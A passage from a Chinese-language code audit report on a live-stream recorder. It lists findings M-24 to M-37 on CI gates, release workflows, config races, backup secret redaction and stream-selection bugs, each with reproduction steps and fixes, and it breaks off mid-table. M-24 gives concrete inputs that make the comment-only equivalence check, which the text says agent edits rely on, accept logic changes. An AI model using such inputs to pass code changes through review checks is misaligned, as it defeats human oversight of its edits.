- **影响**：插件加载/初始化期或 C 扩展直接写到 stderr 的 `PytestDeprecationWarning`/`RuntimeWarning` 等（pytest 不一定会收进 summary 段）在 `rc=0` 时绕过「有告警即失败」闸门，CI 显示全绿而告警被吞（`ci.yml` 只在 test 与 concurrency 两处这么做，覆盖面漏一半告警源）。
- **修复建议**：把两处首轮 pytest 命令改为同时保留 stdout 与 stderr（如 `pytest ... 2>&1 | tee .ci-pytest-output.txt`，保留 `set -o pipefail`），或在下一轮闸门步骤同时检查一个 stderr 日志文件（stderr 中不得出现 `Warning`/`Traceback` 等告警特征，配合原有 summary 检查与 pytest 步骤 rc=0 前提）。
- **修复成本**：低。

#### M-24 `check_annotations.py` JS 正则起点误判与 HTML `<!--` 字符串误剥，可让逻辑改动在 `--baseline` 判「等价 rc=0」
- **位置 / 类型**：`scripts/check_annotations.py:138`（`iter_source_files` 把 `web/` 下 `.js`/`.html` 纳入等价比对）、`:294`（`regex_prefix = set("...")` 只含标点字符）、`:356`（`if char == "/" and (prev_sig == "" or prev_sig in regex_prefix):` 用前一个**字符**判正则起始）、`:379`（`without_comments = re.sub(r"<!--.*?-->", "", src, flags=re.S)`）、`:602`（`code_signature` 比较）| 门禁假绿（纯注释重构等价校验失真）/ 中等。
- **主控端到端复核实测**：在 `%TEMP%` 两个临时目录 `A/`、`B/` 下分别放 `web/f.js` 与 `web/index.html`，调用模块自身的 `take_snapshot(A, snap)`（rc=0，快照 1 文件）和 `check_equivalence(B, snap)`：
  - JS：A 为 `function f(s){ return /[//]/.test(s); doOld(); }`，B 把 `doOld()` 改成 `doNew()` → 签名输出两边都只有 `['function f(s){ return /[']`（`return` 结尾字母 `n` 不在 `regex_prefix` 里，`return` 后的 `/` 被误判成除号，随后正则字符类 `[//]` 中的 `//` 被当成单行注释起点删到行尾，把后面的 `doOld()`/`doNew()` 全吞了）→ **`check_equivalence` 打印「等价 1 个文件」并返回 `rc=0`**。
  - HTML：A 为 `<script>const x = "<!--"; doOld(); /*--></script>`，B 同样只改 `doOld`→`doNew` → 字符串里的 `"<!--"` 被正则 `<!--.*?-->` 匹配到 `/*-->` 整段删去 → 同样返回 **`rc=0`「等价 1 个文件」**。
- **影响**：`check_annotations.py --baseline` 是仓内「纯注释重构只允许改注释」证明的核心门禁（AGENTS 注释修改约定依赖它证明只动注释）。上述两类字符串/正则形态一旦出现在 `web/*.js`/`web/*.html` 或经剥离后的文本中，批量文本改写工具或人为夹带的逻辑修改可以一路绿灯通过等价校验。
- **修复建议**：① 识别 `/` 是否正则起始时检查前一个完整标识符 token（排除 `return`/`throw`/`case`/`typeof`/`void`/`delete`/`in`/`of`/`yield`/`await` 等前词），并正确处理正则字符类 `[...]` 内的 `/` 与转义；② HTML 剥离跳过 `<script>...</script>` 与 `<textarea>` 文本区（可用 Python 标准库 `html.parser` 定位），或对 `<script>` 内部改走 `strip_js_comments`；③ 若短期不做完整词法器，按 M-22 思路收紧工具声明并在 `--help`/注释明确 JS 正则复杂字面量需补单测。补这两条「逻辑改动必须 `rc != 0`」的反向用例（放进 `tests/` 永久锁）。
- **修复成本**：中。

#### M-25 `smoke_test.py` 的 `expect_json` 断言遇非 object 合法 JSON 响应整条跳过并判 PASS（当前 CI `smoke_web.json` 正在使用 `expect_json`）
- **位置 / 类型**：`scripts/smoke_test.py:319-334`（`if expect_json:` 内 `if isinstance(parsed, dict):` 无 `else` 记错，最后 `result["passed"] = len(errors) == 0`）；当前启用方 `scripts/smoke_web.json`（`checks[1]` 对 `/health` 配置了 `"expect_json": { "status": "ok" }`）| 门禁假绿 / 中等。
- **主控复核实测**：monkeypatch `st.urllib.request.urlopen` 返回 status=200、body 为 `[{"status": "bad"}]`（合法 JSON 数组），调用真实 `st.run_check({"url": "http://127.0.0.1:1/", "expect_json": {"status": "ok"}}, None, 5)`：实测返回 `passed: True, errors: []`。P14 对字符串标量与 `null` 的探针亦同结果。
- **影响**：`/health` 或任何配置了 `expect_json` 的接口若因框架路由错误/异常处理器返回 200 + JSON 数组、字符串或 `null`（而不是预期的 JSON object），冒烟测试既不报「字段不匹配」也不报「结构错误」，直接给出 `passed=True` 与退出码 0，Web 冒烟门禁对该接口结构退化成「只看状态码 200」而浑然不知。
- **修复建议**：在 `if expect_json:` 块内增加 `elif parsed is not None:`（注意区分 `json.loads` 本身失败已记错的情形与字面 JSON `null` 响应——建议记录一个 `parse_failed` 布尔值，只要不是解析异常且 `not isinstance(parsed, dict)` 就向 `errors` 追加 `响应 JSON 非 object（实际类型 <type>）`），补数组/null/字符串三种反向用例。
- **修复成本**：极低。

#### M-26 `build-release.yml` `release-guard` 无「本轮新建」判据可删除已发布的正式 Release，且预建 Release 以 `draft:false` 提前公开
- **位置 / 类型**：`.github/workflows/build-release.yml:231-238`（tag 已存在则跳过创建）、`:240-252`（`Preallocate GitHub Release` 用 `softprops/action-gh-release@v3` 写死 `draft: false`、`prerelease: false`）、`:494-522`（`release-guard` 条件 `always() && (is_release || workflow_dispatch&&create_release) && needs.build.result != 'success'`，`:515` 只查 Release 是否存在，`:519` 查出附件数 `count` 只用于打印日志，`:521` **无条件** `gh release delete "$TAG" --repo "$REPO" --yes`）| 逻辑/发布运维（不可逆删除已发布资产）/ 中等。
- **主控复核**（静态控制流与 GitHub Actions 语义推演，未实际执行 `gh`）：
  - `needs.build.result != 'success'` 在矩阵 build 被 skip 时同样成立（`skipped != 'success'` 为 True），而 `build` 的 `needs` 包含 `release-create`，若 `release-create` 失败导致 `build` 被 skip，`release-guard` 因 `if: always()` 依然会执行。
  - 若维护者在已存在 `vX.Y.Z` tag/版本的分支上手动 `workflow_dispatch` 并勾选 `create_release: true`（或在已发版 tag 重跑失败 job），`Preallocate` 步骤因 tag 已存在只会复用/更新同名既有 Release，而 `release-guard` **完全不检查这个 Release 是不是本轮新建的、也不检查里面是否已有完整正式附件（`count` 算出来不用）**，直接把历史正式 Release 连同附件删除（`gh release delete` 不带 `--cleanup-tag` 只删 Release 记录与资产，tag 保留）。
  - 另在正常发版窗口内，Preallocate 以 `draft: false` 建空 Release，若因故在 Finalize 前公开可见，GitHub 还会把它标成 Latest（空附件正式版对外暴露窗口）。
- **影响**：特定手动运维操作叠加构建失败/跳过条件下，可**误删对外已发布的正式 Release 及其全部安装包附件**，造成用户下载链接失效和已发布制品不可恢复（tag 虽在，已签名/已上传 Release 资产需重跑重传才能恢复，且外部下载计数与链接元数据丢失）。
- **修复建议**：① Preallocate 改为 `draft: true`，由 `release` job 的 Finalize 阶段在全部附件上传校验通过后再转为 `draft: false`（消除空壳提前公开窗口）；② 在 Preallocate 前查询该 tag 是否已存在 Release 及其附件数，把「本轮是否新建/是否覆盖既有」写入 step/job output 传给 `release-guard`，`release-guard` 只对**本轮新建**且附件不全的 Release 执行删除；对已存在既有资产的 Release 仅打 `::warning::` 提示绝不删除。
- **修复成本**：中。

---

### 4.4 配置读写、录制核心与选源契约（M-27～M-36）

#### M-27 `config_io.py` 配置写回旧快照丢并发更新/清注释、锁外 `add_section` 竞态抛错与 `update_file` 读失败反向覆写
- **位置 / 类型**：`src/config_io.py:263-296`（`read_config_value`：`267-276` 在锁外对传入的 5 个固定节做 `if ... not in sections(): add_section`，`:278` 只捕 `NoSectionError, NoOptionError`；`:281` 才进 `with main.file_update_lock`，锁内未重读磁盘而是 `:293` `config_parser.write(buffer)` 把入参解析器整份序列化后 `:295` 写 `main.config_file`）；上游调用方 `main.py`（`_hot_reload_config` 后锁外从 `:5267` 起数十次调用 `read_config_value(config, ...)`）；同文件 `src/config_io.py:74-86`（`update_file` 读异常分支用 `main.ini_URL_content` 原子覆写 `file_path`）| 并发/数据一致性（丢配置更新）/ 中等。
- **主控复核实测**（临时目录 + 安全 `main` 桩模块）：
  - (a) **旧快照覆盖 + 清注释**：调用方先在锁外构造解析器（`key_a = 1`、带 `# IMPORTANT_COMMENT`），随后外部（如 Web 面板）写盘更新为 `key_a = 2`；再调 `read_config_value(p_old, "推送配置", "missing_opt_xyz", "def_val")` 触发缺键补写——实测磁盘 `key_a = 2` **被覆盖回旧值**、`IMPORTANT_COMMENT` **注释全部消失**。锁只互斥了 `:281-295` 这一次写文件本身，保护不了「锁外读快照 → 锁内整份覆盖」之间的基线过期。
  - (b) **锁外 `add_section` 并发崩溃**：用 `Barrier` 对齐两个线程同时通过 `:267` `not in config_parser.sections()` 检查再调 `add_section`：实测其中一个线程逃逸未捕获的 **`configparser.DuplicateSectionError`**（`except` 元组不含它）。
  - (c) **`update_file` 反向覆盖外部新改动**：外部编辑器把 `URL_config.ini` 按 GBK 编码保存（含新房间 URL 行）导致 `utf-8-sig` 读取抛 `UnicodeDecodeError`，进入 `:74` 分支后用旧的 `main.ini_URL_content` 快照执行 `_atomic_write_text`——实测磁盘文件字节被改写、外部刚写入的新房间 URL **消失**、旧快照 URL 复活。注意 `:73` 紧邻上方注释刚写「读失败无需快照恢复，返回 old_str 即可」，与 `:83-86` 实现逐字矛盾（且 `:256-257` 显示快照只在 `update_file` 自己成功写盘时更新，本就落后于外部写入）。同文件 `update_file` 的读取段本身持有 `main.file_update_lock`（`:50`），但那把锁管不到本进程之外的编辑器/外部进程。
- **影响**：录制引擎热更新配置（百余次 `read_config_value` 集中在一轮开头）与 Web/GUI 配置写入或 Cookie/token 热刷新并发时，缺键自愈补写会把别人的并发修改整份回滚并抹掉用户全部注释；外部编辑器改配置时偶发触发旧快照反向覆盖房间列表；并发补建节时抛未捕获 `DuplicateSectionError`。
- **修复建议**：① `read_config_value` 缺键补写改为**在持锁后重新从磁盘读取最新 INI**、只 `set` 缺失的单个键再原子写回（或委托 `web_config.update_config_line` 行级补写，保留注释），不要整份序列化入参快照；锁内同步更新调用方 parser 也在锁内完成；② `add_section` 移入 `file_update_lock` 内并捕获 `configparser.Error`（或 `DuplicateSectionError`），只补调用方实际请求的 `section` 而非硬编码塞 5 个节；③ 删除 `update_file:84-86` 用 `ini_URL_content` 覆写磁盘的分支，读失败只记日志并 `return old_str`（原子写已保证不会把文件截成空文件，旧恢复前提已不存在）。
- **修复成本**：中。

#### M-28 备份脱敏 `_redact_ini_secrets` 把所有缩进行一律当续行，节首缩进敏感键明文进备份
- **位置 / 类型**：`src/config_io.py:418`（`key_line_re = re.compile(r"^(\s*)([^=:：\r\n]+?)(\s*[=:：]\s*)(.*)$")` 明确捕获前导缩进 `group(1)`，说明函数设计允许键带缩进）与 `:433-440`（在到达 `key_line_re.match` **之前**就写 `if raw_line[:1].isspace(): ... continue` 无条件跳过所有缩进行）| 安全（备份副本凭据明文泄露）/ 中等。
- **主控复核实测**（精确区分两种情形，修正子代理 P10 的笼统表述）：
  - 情形 1（紧随非缩进键之后的缩进行）：`[Cookie]\ndouyin = normal\n  sessionid = SECRET` 经 `configparser` 解析确实属于 `douyin` 的多行续行，`_redact_ini_secrets` 输出 `douyin = ***` 和 `  ***`——因为 `_looks_like_secret_value` 在合并后的值里检出了 `sessionid=` 触发值型掩码，**此情形不泄漏**（子代理断言此情形泄漏不成立，见 §7.2）。
  - 情形 2（节首缩进键，例如用户给某节首行键加了 2 空格缩进，或前一节遗留状态边界）：输入 `[Cookie]\n  sessionid = LIVE_COOKIE_SECRET_XYZ999\n` 时，`configparser` 实测把它解析为**独立键** `{'sessionid': 'LIVE_COOKIE_SECRET_XYZ999'}`（节内尚无上一条 option 可续），而 `_redact_ini_secrets` 因 `:434` 提前 `continue` 原样输出原文，`secret leaked? True`（`key_line_re` 中的 `(\s*)` 组成为不可达代码）。
- **影响**：默认开启的配置备份（`backup_config/config.ini_<时间戳>` 保留多份）在节首键带缩进（或上一行缩进结构变化）时对敏感键完全跳过键名/值形态双重脱敏，Cookie、密码、token 明文写入长期保留的备份文件，绕过备份脱敏防线的承诺。
- **修复建议**：跟踪上一条已识别键行的缩进 `prev_indent`（节首行后重置 `prev_indent = -1` 或 None），仅当 `raw_line` 缩进**严格大于** `prev_indent` 且当前确实有活动键时才按续行处理；否则让缩进行正常落入 `key_line_re.match` 走键名+值脱敏分支，补「节首缩进键脱敏 + 普通多行值不误抹」双向用例。
- **修复成本**：低。

#### M-29 `main.py` 守护循环中弹幕 `stop()` 抛错会跳过 ffmpeg 终止/注销/清状态并穿透 `finally`
- **位置 / 类型**：`main.py:1387-1399`（stall 分支 `:1389` 先 `_converged = True`，`:1391` 才 `danmaku_collector.stop()`，之后 `:1392-1394` 才 terminate/unregister/clear）、`:1414-1430`（手动停止分支 `:1415` 先置 `_converged = True`，`:1420` `stop()` 在 `:1422` terminate 之前）、`:1432-1450`（`finally` 中 `:1440` `danmaku_collector.stop()` 无 `try` 包裹，`:1446` `if process is not None and not _converged:` 兜底被 `_converged=True` 屏蔽）| 缺陷（子进程与状态泄漏）/ 中等。
- **主控复核**：实读 `check_subprocess` 该段完整控制流确认顺序无误。逻辑链：当 `_watchdog == "stall"` 且 `danmaku_collector.stop()` 抛出异常时 → `:1392-1394` 终止与注销代码被跳过 → 进入 `finally` → `:1440` 再次无保护调用 `stop()`（若再次抛错，异常直接从 `finally` 穿透；即便第二次不抛，`:1446` 因 `_converged` 已为 True 也跳过 `:1447-1450` 的进程存活终止/注销/清 `record` 操作）。手动停止分支（`:1415-1428`）在 `:1420` 抛错时同样导致 `:1422` `terminate_ffmpeg_process` 与 `:1428` `unregister` 不执行。P01 的 AST 提取桩探针在 stall 路径实测得到 `terminate=0、unregister=0、clear_record_info=0`、`recording` 仍含该房间。
- **影响**：弹幕采集器关闭异常时，原本设计为「无论如何都回收录制资源」的守护 `finally`（`:1433` 注释）反而失效：ffmpeg 成为无守护孤儿进程继续拉流写盘，`recording` 集合残留幽灵条目阻塞后续录制，`url_config` 状态与实际进程不符。这也违反「异常清理段不得让被清理资源泄漏」的基本工程准则。
- **修复建议**：所有 `danmaku_collector.stop()` 用独立的 `try ... except Exception` 包裹并记告警，保证绝不打断后续 ffmpeg 清理；把 `terminate → unregister → clear_record_info → recording 状态清理` 收敛进 `finally` 的独立 `try/finally` 保护段，判据改为「进程是否已注销/是否仍存活」（而非会被提前置位的 `_converged` 标志）。
- **修复成本**：中。

#### M-30 ffmpeg `rc=0` 但产物文件/分段确实不存在（`_record_output_bytes` 返回 `-1`）被 `0 <=` 排除而判成功
- **位置 / 类型**：`main.py:1486-1506`（`:1487-1489` 把 `None` 归成 `-1`，`:1490` `if 0 <= _produced_bytes < _MIN_VALID_RECORD_BYTES:`）对照 `main.py:1056-1079`（`_record_output_bytes` 头注释 `:1056` 定义 `-1 路径/分段确实不存在；None 观测失败（目录不可读）`、`:1065-1066` 注释明写「文件不存在即「本轮还没写出产物」，这正是要判停滞的真实零产物信号，故保持 -1 而不是 None」）| 逻辑（判据写反/信号混淆）/ 中等。
- **主控复核**：Read 两处源码确认契约矛盾：定义方明确规定 `-1` 代表**确认无产物（应判失败）**、`None` 才代表观测异常；调用方却把 `None` 折算成 `-1` 后又用 `0 <= _produced_bytes` 把 `-1` 排除在「空产物按失败处理」分支之外。由于 `_produced_bytes` 只可能为整数或已被转成 `-1`（不会仍为 None），当单文件录制 `os.path.getsize` 抛 `OSError`（文件不存在）或分段录制找到 0 个分段文件时返回 `-1` → `0 <= -1` 为 False → 跳过 `:1491-1506` 的告警/记失败/`return False`，直接进入后续转码与成功收尾分支（`record_success`、撤销探针退避、打印「录制完成」）。
- **影响**：ffmpeg 异常提前返回 `rc=0`（如 segment muxer 未产出任何分段即退出、外部清理程序移走产物、写盘路径异常）时，本应触发「空产物判失败并保留退避」保护的场景被误判为录制成功：释放重试压力、撤销坏线路退避（健康线路黑名单机制被反向干扰）、向用户输出虚假的「直播录制完成」。
- **修复建议**：按定义方三态契约处理：区分 `None`（目录观测失败——若需豁免须单列明确策略，不要与 `-1` 混同）与 `-1`（确认零产物），对确认零产物判据改为 `_produced_bytes is not None and _produced_bytes < _MIN_VALID_RECORD_BYTES`（其中 `-1` 自然落入 `< MIN`，或用显式 `_produced_bytes == -1 or (0 <= _produced_bytes < MIN)` 并修正 `:1488` 注释），为「rc=0 但无文件」补失败用例。
- **修复成本**：极低。

#### M-31 录制结束后 `count_time` 被重置导致快检条件恒真，且 `x = 30` 覆盖刚加的 `+60s` 瞬时错误退避
- **位置 / 类型**：`main.py:3961`（轮初 `count_time = time.time()`）、`:4678`（`_run_ffmpeg_record` 返回后立即 `count_time = time.time()`）、`:4693-4713`（`:4699` `x = x + 60` 瞬时错误退避 → `:4708-4711` `if record_finished: count_time_end = time.time() - count_time; if count_time_end < 60: x = 30`；`:4713` 注释写「不要在此把 x 重置回 num：那会让上面的 +60s 退避永远不生效」）| 逻辑（恒真分支 + 退避覆盖）/ 中等。
- **主控复核**：Read 控制流确认 `:4678` 与 `:4709` 之间只有本地变量赋值与 `x` 计算（无任何耗时录制/IO 调用），因此 `time.time() - count_time` 恒为毫秒级差值，`if count_time_end < 60:` **恒为 True**（死条件）。同时当房间此前已累积 `sum(error_window) >= 5`（`:242` 为全局 `deque(maxlen=10)`，由推送等路径维护）触发 `:4698-4699` 加 60s 退避、而本轮 `record_finished` 为 True 时，`:4711` 直接赋值 `x = 30` 把 `:4699` 刚加的退避冲掉——与 `:4713` 自己写下的警告矛盾。
- **影响**：快检间隔逻辑失去「时长/窗口」判据退化为每次录制后固定 30s 重试（不论录制了 5 分钟还是 6 小时），并在存在瞬时错误退避需求时覆盖 +60s 冷却，让故障线路更快进入下一轮请求（增加触发平台风控的概率）。
- **修复建议**：明确产品意图并二选一收敛：若意在「录制时长 <60s 时结束后快检」，应删除 `:4678` 的 `count_time = time.time()`（保留 `:3961` 轮初计时）；若意在「每次录制结束后固定 30s 快检」，应删掉恒真的 `count_time` 条件并写清注释；同时改 `x = 30` 为不削弱既有退避的形式（如仅在 `sum(error_window) < 5` 时设置，或 `x = max(x, 30)` / 保留较大退避值），同步修正 `:4707` 注释与实现对齐。
- **修复成本**：低。

#### M-32 `_app_root()` 与 `logger.py` `script_path` 用 `sys.argv[0]` 推导根目录，pip console_script 入口下定位进 venv `Scripts/`
- **位置 / 类型**：`main.py:287-296`（非冻结分支 `:291` `os.path.split(os.path.realpath(sys.argv[0]))[0]`，派生 `config_file`/`url_config_file`/`backup_dir`/`default_path` 等）、`src/logger.py:51-58`（同款 `_app_root()`，`script_path` 被 `ffmpeg_install`/`node_install` 当作运行时二进制安装目录，并用于 `logger.py` 定位 `config/config.ini`）；已声明的 console_script 入口 `pyproject.toml:83-86`（`douyin-recorder = "main:main"`、`douyin-recorder-gui = "gui:main"`、`douyin-recorder-web = "web:main"`）| 缺陷（安装入口路径定位错误）/ 中等。
- **主控复核实测**：AST 提取 `_app_root()` 在隔离命名空间执行，设 `sys.argv[0] = r"D:\repo\.venv\Scripts\douyin-recorder.exe"`（冻结标记 False），返回值实测为 `r"D:\repo\.venv\Scripts"`。`logger.py` 同逻辑同样返回 `<venv>/Scripts`。
- **影响**：用户按标准 Python 包方式 `pip install .` 后通过 `AGENTS.md`「入口点」文档明列的 `douyin-recorder` / `douyin-recorder-gui` / `douyin-recorder-web` 命令启动时（而非在项目根目录 `python main.py`），程序忽略项目根配置，在虚拟环境的 `Scripts/config/` 下另建一套空配置与默认参数，`logs/`、录像输出以及自动下载的数百 MB `ffmpeg/`、`node/` 全部落进 venv 的 `Scripts/` 目录；`logger` 还因读不到真实 `config.ini` 导致日志配置失效。
- **修复建议**：非冻结模式下以模块文件位置推导项目/包根（`Path(__file__).resolve().parent` 对 `main.py`；`Path(__file__).resolve().parent.parent` 对 `src/logger.py`）或查找项目根标志文件，仅在显式直接运行脚本文件（非 console_script 包装器）时兼容旧路径；补一个以模拟 console_script `argv[0]` 调用 `_app_root` 的测试（用 AST/子进程桩，不触发 `import main` 副作用）。
- **修复成本**：低。

#### M-33 库函数内部懒 `import main` 触发 `main.py` 顶层重副作用，`main.py` 导入期副作用未收敛到显式入口
- **位置 / 类型**：
  - 隐藏 `import main` 点：`src/utils.py:733-740`（`_url_config_write_lock` 内部 `:735` `import main as _main`，`utils.update_config` 在 `:757` 经它加锁——全仓几十处 Cookie/token 配置回写都走这条路）、`src/spider.py:6730-6736`（淘宝票据回写分支 `import main as _main` 只为取 `file_update_lock`，而 `spider.py` 已直接 import 了 `web_config`，`file_update_lock` 本身就是 `web_config._config_write_lock` 的别名）。
  - `main.py` 顶层导入期副作用：`main.py:643-649`（模块级 `atexit.register(archive_runtime_logs...)`、`atexit.register(cleanup_all_ffmpeg_processes)`、`atexit.register(close_all_clients_sync)`）、`:4810`（`t3.start()` 启动 `while True` 常驻备份线程）、`:4954`（`builtins.print = translated_print` 全局替换内建 `print`）。正面确认：上轮 `signal.signal` 已移入函数，不在导入期执行（主控 Grep 确认 0 处模块级 `signal.signal`）。
  - 类型：缺陷（模块导入副作用/跨组件污染）/ 中等。
- **主控复核**：AST 核实 `main.py` 上述 `atexit.register`（3 处）、`t3.start()`（`:4810`）与 `builtins.print = ...`（`:4954`）均位于模块顶层无 `if __name__` / 显式 init 函数守卫；`utils.py:733-740` 与 `spider.py:6730` 的 `import main` 位于普通库函数内，未做惰性解耦（只避免了 import 时的直接循环报错）。`main.py` 顶层副作用经主控 `pytest --collect-only` 实证会真实运行（触发杀 ffmpeg 清理与 `logs/` 归档）。
- **影响**：任何只把项目当库使用的脚本、工具、测试或第三方集成只要调一次 `utils.update_config` 或触发一次淘宝 cookie 刷新，就会间接触发整个 `main.py` 顶层执行：全局劫持该进程所有库的 `print`、启动每轮写备份的常驻线程、向当前进程注册「退出时杀掉全部 ffmpeg 进程并归档日志」的 `atexit` 回调——宿主进程正常退出时会把机器上/同进程其它录制任务的 ffmpeg 一并清掉！上一轮审查（L-05）指出导入期信号副作用后只把 `signal` 移进了函数，其余三类副作用与内部反向 `import main` 仍在。
- **修复建议**：① `_url_config_write_lock` 直接引用唯一事实源 `src.web_config._config_write_lock`（删除 `import main`），`spider.py:6730` 同样直接用已导入的 `web_config._config_write_lock`；② 把 `main.py` 的 `atexit` 注册、常驻备份线程启动、`builtins.print` 包装以及顶层配置补写统一收进 `main()` / 显式 `init_runtime()`（Web/测试入口显式按需调用），模块导入期只保留纯常量与函数定义。
- **修复成本**：中。

#### M-34 `stream_select` 对 h265 `record_url` 的过滤晚于 `last_resort` 计算，使唯一非 h265 候选失去末位放行后整轮无源
- **位置 / 类型**：`src/stream_select.py:1302-1313`（`record_url_enabled` 初值未剔除 h265 情况即用于算 `has_fallback`）、`:1458-1467`（循环内 `last_resort=is_last and not record_url_enabled`）、`:1490-1494`（**循环结束之后**才判断 `_is_h265(record_url_str) and not h265_copy_ok` 把 `record_url_enabled = False`）| 逻辑（选源顺序错误）/ 中等。
- **主控复核实测**：桩 `ss._validate_stream_url`（只在 `last_resort=True` 时返回 True，模拟非末位候选遇 CDN 偶发 HEAD 405 等被拒、而末位候选按领域约束放行交 ffmpeg）、桩 `_probe_client` 返回 None，传入 `port_info = {"is_live": True, "flv_url": "https://cdn.example.com/normal_stream.flv", "record_url": "https://cdn.example.com/backup_stream.flv?codec=h265"}`（保存容器不支持 HEVC 直拷），调用真实 `ss.select_source_url`：实测 `normal_stream.flv` 被以 **`last_resort=False`** 探针（拒绝），循环结束后 `record_url` 才因 h265 被关闭，最终函数返回 **`None`**（本轮无可用源），桩记录调用为 `[('https://cdn.example.com/normal_stream.flv', False)]`。
- **影响**：修复上轮 M-13「h265 过滤绕过 `record_url`」时把过滤代码放错了位置（放在了选源循环后），破坏了选源硬约束「末位候选只告警放行」（出处 `dlr-domain-constraints`）在「`record_url` 因 h265 实际不可用」场景下的适用：唯一可录的非 h265 候选被当成「还有备选」按非末位严格探针误杀后，`record_url` 又被关掉，两头落空放弃本轮录制。
- **修复建议**：把 `record_url` 的全部可用性收敛（含 HLS 排除开关、`_is_h265(record_url_str) and not h265_copy_ok` 剔除）**前移到循环之前**（与 `:1308` `record_url_enabled` 初值一并算完），再基于最终有效的 `record_url_enabled` 计算 `has_fallback` 与每轮的 `last_resort`；补「唯一非 h265 FLV + h265 `record_url` 被拒时末位放行」用例。
- **修复成本**：低。

#### M-35 HLS 探针以跳转前 `playlist_url` 解析相对变体/分片 URL，302 换路径或换域后误杀可达源
- **位置 / 类型**：`src/stream_select.py:399-405`（`_ProbeResponse` 只保存 `status_code/headers/text`，丢弃了 `resp.url`）、`:408-439`（`_bounded_probe_get` 在 `client.stream` 内跟完重定向后构造 `_ProbeResponse` 不带最终 URL）、`:714`（`media_url = playlist_url`）、`:729`（`_pick_master_variant(text, media_url)`）、`:751`（`media_url = variant_url`）、`:762`（`seg_url = urljoin(media_url, seg_line)`，其中相对 `seg_line` 以 `media_url` 拼接）| 缺陷（HLS 探针假阴性误杀源）/ 中等。
- **主控复核实测**（真实 `httpx.Client(transport=httpx.MockTransport(...), follow_redirects=True)` 驱动未打桩的 `_bounded_probe_get` 与 `_probe_hls_segment`）：设置 `/a/start.m3u8` 302 跳转到 `https://cdn.example.com/b/dir/master.m3u8`，返回含相对分片 `seg1.ts` 的媒体清单，且只有 `/b/dir/seg1.ts` 存在（200），`/a/seg1.ts` 返回 404。运行 `_probe_hls_segment` 实测返回 **`False`**，实际请求序列为：
  ```
  ['https://cdn.example.com/a/start.m3u8',
   'https://cdn.example.com/b/dir/master.m3u8',
   'https://cdn.example.com/a/seg1.ts']   <-- 拼到了旧目录 /a/ 而非最终目录 /b/dir/
  ```
  日志打印「HLS 播放列表可达但媒体分片不可达(404)，列表层为假绿」。
- **影响**：CDN 签名播放列表经 302 跳转到不同目录或不同 CDN 域名（非常常见）且清单内使用相对变体/分片路径时，探针把分片请求拼到跳转前旧路径上，得到 404 后**把完全可录的 HLS 源误判为假绿剔除**，错误回退到次档甚至不可用的源（若触发非末位误杀或配合 M-34 漏掉末位保护）。同理 `:747,774` 的 `_headers_for_derived_hop(playlist_url, ...)` 用原始 URL 而非最终落地 URL 判同域剥 Cookie，跨域跳转后 Cookie 归属判断也会偏离真实清单来源域。
- **修复建议**：给 `_ProbeResponse` 增加 `url: str` 字段（取 `str(resp.url)` 最终响应 URL），`_bounded_probe_get` 填充它；`_probe_hls_segment` 初始及每次变体列表 GET 后用返回的最终 URL 更新 `media_url`，并以最近一次列表的最终落地 URL 作为 `_headers_for_derived_hop` 的同域比较基准。补 302 换目录相对分片 `MockTransport` 用例。
- **修复成本**：低。

#### M-36 微博 `play_url_list` 的「两组候选」构造与 `main → stream.get_stream_url` 画质索引消费契约冲突
- **位置 / 类型**：`src/spider.py:4816-4828`（注释明写「第二组候选去掉画质后缀回退到默认清晰度，**两组都进 play_url_list 由上层按可达性校验**；单路缺失时该路留空串」，纯 FLV 时补 `result["record_url"] = flv_url`）；消费侧 `main.py:2768`（`stream.get_stream_url(json_data, record_quality, hls_extra_key="m3u8_url")` 未传 `url_type`，用默认 `url_type` 走画质索引分支）；`src/stream.py:404-412`（`_pad_list` 用末元素补齐到 6 项）、`:1298`、`:1327-1329`（`url_type == "m3u8"` 分支写 `data |= {"m3u8_url": m3u8_url, "record_url": m3u8_url}`，不读上游 `flv_url` 也不保留上游非空 `record_url`）| 逻辑（跨模块数据契约不匹配）/ 中等。
- **主控复核实测**：按 `main.py:2768` 的真实调用参数串联运行 `stream.get_stream_url`：
  - 微博纯 FLV 房间（`play_url_list` 两元素 `m3u8_url` 均 `""`、`flv_url` 非空，spider 已给 `record_url=flv_url`）→ 输出 `m3u8_url=''`、`record_url=''`，上游辛苦补的 FLV 地址与 `record_url` 全被清空。
  - 非纯 FLV 房间 `play_url_list` 第 0 项为 `https://cdn.example.com/abc_原画.m3u8?auth_key=TK`、第 1 项为 `m3u8_url.split("_")[0] + ".m3u8"` = `https://cdn.example.com/abc.m3u8`（spider 的 `split("_")[0]` 同时截掉了 `?auth_key=` 签名）：请求 `BD` 档（索引 1）经 `_pad_list` 补齐后选中下标 1（第二组「回退项」），输出 `m3u8_url` 变成 **`https://cdn.example.com/abc.m3u8`（丢失 `?auth_key=TK`）**；请求 UHD/HD/SD/LD（索引 2~5）也全落在第二组。
- **影响**：spider 侧假设上层按「候选列表可达性」在两组候选里挑选（FLV 兜底与回退语义），而 `main.py` 的微博 resolver 却把它当「标准 6 档画质字典列表」传给 `get_stream_url` 按下标取一档。结果是**微博纯 FLV 房间永远不录制**、非 OD 画质档普遍丢失签名参数而拉流 403/404，用户看到「在播」却录不到或秒断。
- **修复建议**：统一微博输出契约：若平台只给 1~2 个候选源，不要把它们塞进代表「6 个画质档」语义的 `play_url_list`；可在 `spider` 直接填好 `m3u8_url`/`flv_url`/`record_url`（`m3u8 or flv`）并空 `play_url_list`（`stream.get_stream_url:1294-1296` 对空列表会原样透传保留 `record_url`/`flv_url`，主控 Read 已确认），或让 `_resolve_weibo_com`（`main.py:2768`）改走 `url_type="all"`/`spec=True` 并修正 `spider.py:4821` 剥后缀时保留 query（用 `urlsplit`/`urlunsplit` 或按 path 去后缀）。补「纯 FLV 微博串联到 `select_source_url` 输入」契约测试。
- **修复成本**：中。

---

### 4.5 平台流边界、协议与 Rust 差分（M-37～M-41）

#### M-37 平台「在播但零有效流地址仍 `is_live=True`」假开播族（5 处全部由主控桩复现）
- **位置 / 类型**：`src/spider.py` 5 处解析器 + `main.py:4167-4182`（选源前按 `is_live` 发开播推送的消费侧）+ `src/stream_select.py:1317-1324`（三路地址全空放弃本轮）| 逻辑/缺陷（假开播状态与推送）/ 中等。
- **主控逐处桩复核实测**（monkeypatch `spider.async_req` 构造特定畸形/缺字段响应，禁外网守卫）：
  | 平台与位置 | 桩输入特征 | 主控实测函数返回 | 证据备注 |
  | --- | --- | --- | --- |
